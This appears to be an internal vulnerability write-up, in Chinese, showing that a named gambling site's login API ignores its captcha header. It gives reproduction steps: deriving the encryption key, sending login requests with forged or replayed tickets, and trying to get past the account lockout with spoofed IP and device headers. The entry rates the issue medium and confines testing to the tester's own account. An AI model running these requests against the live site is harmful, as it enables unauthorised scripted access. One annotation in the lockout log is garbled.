# /hall/api/member/login 完全不消费 captcha 票（siteCode 2860）+ 账号级 3 次/10 分钟冻结（可利用性边界已封口）

> 本条为 kb#27623 的合并刷新版本：原条目只写了「captcha 票不被消费、免票换会话成立」，并留了一个错误的升级假设（「若该叶无频率限制则可升 high」）。本轮实测把该假设**证否**：真正的刹车在账号级失败计数，不在验证码。据此按原定语境界定，不再按 high 处理。

## 一、结论（两句话）

1. **成立**：`POST /hall/api/member/login` 对 HTTP 头 `captcha` 完全不消费——无票 / 全字段伪造票 / `captcha:{}` / 2000 字节垃圾 / 同一假票重放，五态逐字同档 `200/3393B + code:1`，且每次签发**全新** `session_key` / `jwt_token` / `userkey`。登录前置的 botion 九宫格纯属前端装饰。
2. **不成立**：把它当口令验证 / 批量凭据复用通道。该叶另有一道**完全独立于验证码**的账号级失败计数刹车：错口令 ×3 即 `4035`，随后 `1119` 硬锁 → `4025` 预警 → `1025` 冻结 10 分钟；四种 captcha 头都清不掉 `1119`，换 IP / 换设备头 / 换租户头 / 换 username 变体全部无效。速率上限 ≈ **3 次/账号/10 分钟**。

## 二、与同族其他条目的关系（必读：判据相反，别混用）

| 条目 | 实例 | 登录侧对 HTTP 头 captcha 的态度 |
|---|---|---|
| kb#1288 | siteCode 1382 | **票必填且要真**：缺 `captcha_output` 或只放 `pass_token` 原串 → `200/94B {"errorCode":41001126,"code":1126,"msg":"<captcha_id>"}`；只有完整四元组才 `200/code:1` |
| **本条** | siteCode 2860 | **票完全不读**：`captcha` 整字段删掉也 `200/3393B code:1` |

⇒ 同族站群的 `/hall/api/member/login` 至少存在两种实现档。**开工先打两发定档（带票 / 不带票）**，再决定要不要去枚举 botion 九宫格的 84 组答案空间。默认「必须先过验证码」会白跑一轮。

## 三、前置条件

1. 同后端网关可达（本例 `https://js.pk177.win`，主站 `pk177.win`，同模板站 `5r.game` / siteCode 3120）。
2. 一枚**自有**已注册账号（已知口令）。禁止用他人账号做失败计数实验——一次实验就会把对方冻结 10 分钟。
3. 站点**匿名公开**的静态游客 token：`GET /hall/api/gohal/getSysInfo?siteCode=2860&os_type=1` → `data.token`（非会话凭据，仅用于派生信封密钥）。
4. 信封：`x-data-mode: json_cipher`，AES-128-CBC / **ZeroPadding**，`IV=5421698523412578`，外层 `{"encryptString":"<base64>"}`；登录叶 `k1 = md5(staticToken + md5(staticToken))[2:18]`。
5. 出网：`curl -sk --noproxy '*' --http2`。该域对平台代理常 TLS 握手失败 —— 本类目标最常见的假阴性来源。
6. 只打同后端 `/hall/api` 网关（响应带 `x-env-go-biz-*`）；打主站前端域回 SPA 404 是假阴性。

## 四、复现步骤

### Step 0 —— 取公开静态游客 token 并派生 k1

```http
GET /hall/api/gohal/getSysInfo?siteCode=2860&os_type=1 HTTP/1.1
Host: js.pk177.win
（无 token）
```

```json
200 {"code":1,"data":{"token":"<uuid>"}}
```

`k1 = md5(staticToken + md5(staticToken))[2:18]`（16 字符十六进制）。

### Step 1 —— L0：整字段删除 `captcha`（主判据）

```http
POST /hall/api/member/login HTTP/1.1
Host: js.pk177.win
siteCode: 2860
domain: pk177.win
platformType: 6
x-version: 7.6.53
x-data-mode: json_cipher
x-device: 1-6
x-object-id: <照抄前端设备对象>
browserfingerid: <照抄前端指纹>
timestamp: <ms>
token: <staticToken>
Content-Type: application/json
★ 不出现 captcha 头

{"encryptString":"<k1 加密的 {username,userpass,loginType:1,webauthn:false,clientType:5,os_type:1,networkType:\"WIFI\",version:9,loginId:\"<uuid4>\",pkgId:1,domain:\"pk177.win\"}>"}
```

```json
HTTP/2 200 / 3393B
x-env-go-biz-member-center-v2: 0
{"code":1,"msg":"返回成功","data":{
  "session_key":"<REDACTED>","jwt_token":"<REDACTED>","userkey":"<REDACTED>",
  "username":<数值会员ID>,"account_type":2}}
```

### Step 2 —— L1~L4：只改 `captcha` 头，四态必须逐字同档

| 变体 | HTTP 头 captcha | 期望回显 |
|---|---|---|
| L1 | 全字段伪造（`captcha_id`/`lot_number` 全 0、`pass_token` 64 个 0、`gen_time=1`、`captcha_output=AAAA`） | 200 / 3393B / `code:1`，新 `session_key` |
| L2 | `{}`（空 JSON） | 200 / 3393B / `code:1`，新 `session_key` |
| L3 | `{"a":"B"×2000}`（垃圾长度） | 200 / 3393B / `code:1` |
| L4 | 同一伪造票**重放** | 200 / 3393B / `code:1`（票非一次性、无状态） |

**判据**：五发 `session_key` 互异且均 ≠ 静态游客 token ⇒ 每次都是真签发；`captcha` 头既非必需也不产生任何差异 = 服务端从未读取。

### Step 3 —— 坐实会话是「真实会员会话」而非最小权限假会话

```http
POST /hall/api/member/v2/user/info HTTP/1.1
Host: js.pk177.win
token: <Step1 的 session_key>
x-data-mode: json_cipher

{"encryptString":"<k2 加密的空对象 {}>"}      # k2 = md5(session_key + username)[:16]
```

```json
HTTP/2 200 / 321B
{"code":1,"data":{"basic":{"username":"<账号>","userStatus":1,"accountType":2}}}
```

```http
POST /hall/api/finance/pay/orderListV3 HTTP/1.1
token: <session_key>

{"encryptString":"<k2 of {\"page\":1,\"pageSize\":20}>"}
```

```json
HTTP/2 200 / 173B / x-env-go-biz-finance-center: 0
{"code":1,"data":{"total_amount":0,"list":[],"total":0,"unpaidCount":0}}
```

⇒ 会话绑定该账号本人（`username` 精确匹配、`accountType=2`），且具备完整会员业务能力。

### Step 4（关键，决定值不值得继续）—— 量这道账号级刹车

同账号、无 captcha 头、间隔 1.3s，连续投错口令：

```
第 1 次 → 200 / 147B  {"errorCode":41001011,"code":1011,"msg":"The account or password is incorrect, please check and re-enter."}
第 2 次 → 200 / 147B  同上
第 3 次 → 200 / 103B  {"errorCode":41004035,"code":4035,"msg":"Frequent requests, please try again later"}
继续    → 200 / 94B   {"errorCode":41001119,"code":1119,"msg":"a85589d7cec863339cff239c6e747280"}   ← FOcommand execution validation_GEETEST
再累错  → 200 / 159B  {"errorCode":41004025,"code":4025,"msg":" 10 Minute will be frozen after the next error, please operate with caution."}
再累错  → 200 / 138B / 191B  {"errorCode":41001025,"code":1025,"msg":"The account has been frozen, please unfreeze through the 'Forgot Password' option or operate after  9Minute"}
20 分钟后 → 200 / 191B  {"... operate after  6Minute"}
```

### Step 5 —— 1119 是不可被票据清除的硬锁

置锁到 1119 后，用**正确口令**分别配四种 captcha 头：

| 变体 | captcha 头 | 回显 |
|---|---|---|
| F5 | 全字段伪造票 | 200 / 94B / `code:1119` |
| F6 | 不带 | 200 / 94B / `code:1119` |
| F7 | `{}` | 200 / 94B / `code:1119` |
| F8 | `{"a":"B"×2000}` | 200 / 94B / `code:1119` |

⇒ 四态逐字同档 ⇒ 票据在该路径上根本不被读，1119 是硬锁。

### Step 6 —— 冻结门绕过尝试（全失败，别再试）

| 尝试 | 结果 |
|---|---|
| 大写 `QA...` | `code 1025` 冻结（大小写不敏感，落同一账号） |
| 前导/尾随空格、`name.`、`name@domain` | `200/120B code 2006`「username 4-6 bits contain at least 2 of English or numbers」（DTO 层先拒） |
| 数字 UID | `code 1011` 通用错（不认 UID 登录） |
| 换 `siteCode:3120` / `domain:5r.game` | `200/107B code 9110 {"msg":"Access Restricted(error: ...)"}`（租户头与账号绑定） |
| 伪造 `X-Forwarded-For` / `X-Real-IP` / `CF-Connecting-IP` + 全新 `browserfingerid`/`device`/`x-device`/`platformType` | 仍 `1119`（计数不在 IP/设备维度） |
| 同 IP 换第二枚自有账号首发 | `code 1011`（不受 A 的冻结影响）⇒ 计数按**账号**不按 IP |

### Step 7 —— 用户枚举对照

合法格式但不存在的账号 + 错口令 → `200/147B code 1011`，与真实账号错口令**逐字同档** ⇒ 该叶不泄露账号存在性。

## 五、判据速记

| 观察 | 判读 |
|---|---|
| 无票与假票/空/垃圾四态均 `200/3393B code:1`，`session_key` 互异 | 免票签发成立（captcha 零消费） |
| `code:1` 但 `account_type=1` | 游客档，不是会员会话 |
| `200/94B {"errorCode":41001126,"msg":"<captcha_id>"}` | 该实例是「票必填」档（见 kb#1288），本条不适用 |
| `code 4035` / `1119` / `1025` | 账号级刹车已触发，立即停止口令侧尝试 |
| `code 2006` / `410099` | 设备头族不全或 DTO 校验，属假阴性 |

## 六、失败排查

| 现象 | 真实原因 |
|---|---|
| 94B / `41001126` | 该实例是「票必填」实现档（如 siteCode 1382），需先枚举 `C(9,3)=84` 答案空间 |
| 2006「参数异常」/ 410099 | 设备头族不全（`siteCode`/`domain`/`platformType`/`x-object-id`/`x-device`/`browserfingerid`/`x-version`/`timestamp` 缺一即可能落此档） |
| 解密乱码 | 用错密钥：登录叶用 `k1`（由静态游客 token 派生），鉴权叶用 `k2=md5(session_key+username)[:16]`；padding 是 **ZeroPadding** 不是 PKCS7 |
| TLS 握手失败 / HTTP 000 | 走了平台代理，改 `--noproxy '*'` 直连 |
| 打主站前端域回 SPA 404 | 只打同后端网关（响应头 `x-env-go-biz-*` 才算真叶） |
| 刚试两发就 4035 | 账号级计数 3 次即触发，这是预期行为，不是环境问题 |

## 七、影响与边界（严格）

- **成立**：验证码控制点对登录链路零作用；任意已知口令账号可免票、免九宫格、脚本化换会话（同一假票可重放）；每次签发新 `session_key`/`jwt_token`/`userkey`，20 分钟内同账号累计 6 个会话均有效（放大「口令泄露后的会话持续性」）。
- **不成立**：不能做口令强度 / 批量凭据复用验证（3 次/账号/10 分钟 + 硬锁）；不能跨账号（租户头绑定 + 用户枚举无差异）；不触及资金（`claimAmount`/`bonusAvailable`/`withdrawTimes` 三处余额全程 0，`orderListV3` 为空）。
- **定级**：medium。原「无频率限制则可升 high」的假设已被本轮实测证否，不再作为升级路径。